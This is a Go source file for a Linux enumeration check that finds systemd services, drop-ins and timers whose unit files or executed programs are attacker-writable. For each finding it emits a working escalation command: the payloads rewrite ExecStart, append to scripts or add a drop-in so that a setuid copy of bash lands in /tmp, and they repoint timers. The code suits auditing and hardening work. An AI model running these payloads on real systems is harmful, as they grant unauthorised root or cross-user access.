// Package systemctlservices implements check T-08.
//
// It reports systemd services that execute a file an attacker can write, or
// whose unit file an attacker can edit. A service with no User= (or User=root)
// runs as root; one with User=svc runs as svc, so a writable program it starts
// is a user-to-user escalation to svc.
//
// This replaces a version that only read the first ExecStart, stat'd the whole
// value as one path (missing any command with arguments or a "-" prefix), was
// fooled by a commented-out "#User=" line, and aborted the whole directory walk
// on the first unreadable unit.
package systemctlservices

import (
	"path"
	"regexp"
	"sort"
	"strings"

	"linumerator/checks/probe"
)

var unitDirs = []string{"/etc/systemd/system", "/usr/lib/systemd/system", "/lib/systemd/system"}

// execKeys are the directives whose value systemd executes.
var execKeys = []string{"ExecStart", "ExecStartPre", "ExecStartPost", "ExecReload", "ExecStop", "ExecStopPost"}

// interpreters run a script given as their next argument, so that script must be
// checked too, not just the interpreter binary.
var interpreters = map[string]bool{
	"sh": true, "bash": true, "dash": true, "zsh": true, "ksh": true,
	"python": true, "python2": true, "python3": true, "perl": true, "ruby": true,
	"node": true, "php": true, "env": true,
}

// userLine matches a User= assignment. [ \t]* (not \s*) keeps the match on one line, so
// a bare "User=" does not swallow the next line's value; the captured value may be empty.
var userLine = regexp.MustCompile(`(?m)^[ \t]*User[ \t]*=[ \t]*([^\s#;]*)`)

// dropInDirs is the systemd unit search path for drop-ins, highest priority first.
var dropInDirs = []string{
	"/etc/systemd/system",
	"/run/systemd/system",
	"/usr/local/lib/systemd/system",
	"/usr/lib/systemd/system",
	"/lib/systemd/system",
}

// dropIns returns the <name>.d/*.conf files that apply to a unit, in the order systemd
// applies them: a file name in a higher-priority directory masks the same name lower
// down, and the survivors are applied sorted by file name. This finds an /etc override of
// a /usr/lib vendor unit, which reading only the unit's own directory would miss.
func dropIns(t probe.Target, name string) []string {
	chosen := map[string]string{}
	for _, dir := range dropInDirs {
		d := path.Join(dir, name+".d")
		for _, e := range t.Entries(d) {
			if e.IsDir() || !strings.HasSuffix(e.Name(), ".conf") {
				continue
			}
			if _, masked := chosen[e.Name()]; !masked {
				chosen[e.Name()] = path.Join(d, e.Name())
			}
		}
	}
	names := make([]string, 0, len(chosen))
	for n := range chosen {
		names = append(names, n)
	}
	sort.Strings(names)
	out := make([]string, 0, len(names))
	for _, n := range names {
		out = append(out, chosen[n])
	}
	return out
}

// Check reports writable systemd service executables and unit files.
func Check() (bool, string) { return scan(probe.System()) }

func scan(t probe.Target) (bool, string) {
	var findings []probe.Finding
	seenUnit := map[string]bool{}
	seenTimer := map[string]bool{}

	for _, dir := range unitDirs {
		for _, entry := range t.Entries(dir) {
			name := entry.Name()
			if entry.IsDir() {
				continue
			}
			switch {
			case strings.HasSuffix(name, ".service") && !seenUnit[name]:
				seenUnit[name] = true
				findings = append(findings, unitFindings(t, dir, name)...)
			case strings.HasSuffix(name, ".timer") && !seenTimer[name]:
				seenTimer[name] = true
				findings = append(findings, timerFindings(t, dir, name)...)
			}
		}
	}

	sort.Slice(findings, func(i, j int) bool {
		if findings[i].Path != findings[j].Path {
			return findings[i].Path < findings[j].Path
		}
		return findings[i].Evidence < findings[j].Evidence
	})
	return probe.Verdict(t.Report(probe.Dedupe(findings)))
}

// fixDir is the confirm/fix line for a writable directory finding; <dir> appears twice.
const fixDir = "chown root:root <dir>; chmod 755 <dir>   # then systemctl daemon-reload"

func unitFindings(t probe.Target, dir, name string) []probe.Finding {
	unitPath := path.Join(dir, name)
	content, err := t.Read(unitPath)
	if err != nil {
		return nil // unreadable or dangling symlink: skip this unit, not the rest
	}
	var findings []probe.Finding

	// Merge drop-in overrides the way systemd does: from every directory on the unit
	// search path (so an /etc override of a /usr/lib vendor unit counts), not only the
	// directory the unit was found in. A drop-in can change User= or add Exec lines.
	for _, conf := range dropIns(t, name) {
		extra, err := t.Read(conf)
		if err != nil {
			continue
		}
		content += "\n" + extra
		// A writable drop-in is as powerful as a writable unit: it can set ExecStart= or
		// User=. Victim is root, because whoever writes it also chooses User=.
		if perm, ok, _ := t.StatFile(conf); ok {
			if f, w := t.WritableFor(perm, "root", "is a systemd drop-in for "+name+"; rewrite its ExecStart= or User="); w {
				f.Command = "printf '[Service]\\nExecStart=\\nExecStart=/bin/sh -c \"cp /bin/bash /tmp/rb;chmod +s /tmp/rb\"\\n' >> " + conf + "   # drop-in override; runs as the unit's user on restart"
				findings = append(findings, f)
			}
		}
	}

	// systemd applies the LAST User= assignment across the unit and its drop-ins; an
	// empty value ("User=") resets to the default, root.
	victim := "root"
	for _, m := range userLine.FindAllStringSubmatch(content, -1) {
		if m[1] == "" {
			victim = "root"
		} else {
			victim = m[1]
		}
	}

	// The unit file itself: rewriting it changes what runs as the victim. If it is not
	// writable, a writable *directory* lets an attacker rename it and drop a replacement.
	if perm, ok, _ := t.StatFile(unitPath); ok {
		if f, writable := t.WritableFor(perm, victim, "its ExecStart runs as "+victim+"; rewrite it"); writable {
			f.Command = "u=" + unitPath + "; new=$(sed 's#^ExecStart=.*#ExecStart=/bin/sh -c \"cp /bin/bash /tmp/rb;chmod +s /tmp/rb\"#' \"$u\"); printf '%s\\n' \"$new\" > \"$u\"   # in-place rewrite via redirect (needs file write, not dir write); then on restart: /tmp/rb -p"
			findings = append(findings, f)
		} else if f, w := t.ReplaceableFor(unitPath, victim, "defines what runs as "+victim+"; replace the unit file via its writable directory"); w {
			f.Command = strings.Replace(fixDir, "<dir>", path.Dir(unitPath), 2)
			findings = append(findings, f)
		}
	}

	// Each executed program (and any script it interprets). A file that is not writable
	// but sits in a writable directory can be renamed away and replaced.
	for _, value := range execValues(content) {
		for _, target := range execTargets(value) {
			perm, ok, _ := t.StatFile(target)
			if !ok {
				continue
			}
			effect := "is executed by " + name + " as " + victim
			if f, writable := t.WritableFor(perm, victim, effect); writable {
				f.Command = "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> " + target + "   # runs as " + victim + " on restart"
				findings = append(findings, f)
			} else if f, w := t.ReplaceableFor(target, victim, "it "+effect+"; replace it via its writable directory"); w {
				f.Command = strings.Replace(fixDir, "<dir>", path.Dir(target), 2)
				findings = append(findings, f)
			}
		}
	}

	// A writable drop-in directory lets someone add a new .conf that overrides the unit,
	// even when every existing drop-in is read-only. Victim is root: a new .conf sets User=.
	for _, d := range dropInDirs {
		dd := path.Join(d, name+".d")
		if f, w := t.CanCreateIn(dd, "root", "is the drop-in directory for "+name+"; a new .conf here can set ExecStart= and User="); w {
			f.Command = strings.Replace(fixDir, "<dir>", dd, 2)
			findings = append(findings, f)
		}
	}
	return findings
}

// timerFindings reports a writable .timer unit. systemd activates timers as root,
// so rewriting one (its OnCalendar schedule or the Unit= it triggers) runs a unit of
// the attacker's choosing as root. The triggered service's own ExecStart/unit is
// already covered by the .service scan.
func timerFindings(t probe.Target, dir, name string) []probe.Finding {
	unitPath := path.Join(dir, name)
	perm, ok, _ := t.StatFile(unitPath)
	if !ok {
		return nil
	}
	f, writable := t.WritableFor(perm, "root",
		"is a systemd timer activated as root; rewrite its Unit= or OnCalendar to run a unit you control")
	if !writable {
		return nil
	}
	f.Command = "u=" + unitPath + "; new=$(sed 's#^Unit=.*#Unit=evil.service#' \"$u\"); printf '%s\\n' \"$new\" > \"$u\"   # in-place rewrite via redirect (needs file write, not dir write); point the timer at a .service whose ExecStart you can write (see T-08)"
	return []probe.Finding{f}
}

// execValues returns the right-hand side of every Exec* directive.
func execValues(content string) []string {
	var values []string
	for _, line := range strings.Split(content, "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, "#") || strings.HasPrefix(line, ";") {
			continue
		}
		for _, key := range execKeys {
			rest := strings.TrimPrefix(line, key)
			if rest == line { // key is not a prefix
				continue
			}
			rest = strings.TrimSpace(rest)
			// Guard against ExecStart matching ExecStartPre: the key must be
			// followed by '=' (optionally after spaces), nothing else.
			if strings.HasPrefix(rest, "=") {
				values = append(values, strings.TrimSpace(rest[1:]))
				break
			}
		}
	}
	return values
}

// execTargets extracts the files systemd actually runs from one Exec value: the
// program after stripping systemd's special prefixes, plus the script when the
// program is an interpreter.
func execTargets(value string) []string {
	value = stripExecPrefixes(value)
	fields := strings.Fields(value)
	if len(fields) == 0 {
		return nil
	}

	var targets []string
	program := fields[0]
	if strings.HasPrefix(program, "/") {
		targets = append(targets, program)
	}
	if interpreters[path.Base(program)] {
		for _, arg := range fields[1:] {
			if strings.HasPrefix(arg, "/") { // the script being interpreted
				targets = append(targets, arg)
				break
			}
		}
	}
	return targets
}

// stripExecPrefixes removes the leading "-", "@", "+", "!", ":" modifiers
// systemd allows before the command path.
func stripExecPrefixes(value string) string {
	value = strings.TrimSpace(value)
	for len(value) > 0 && strings.IndexByte("-@+!:", value[0]) >= 0 {
		value = strings.TrimSpace(value[1:])
	}
	return value
}
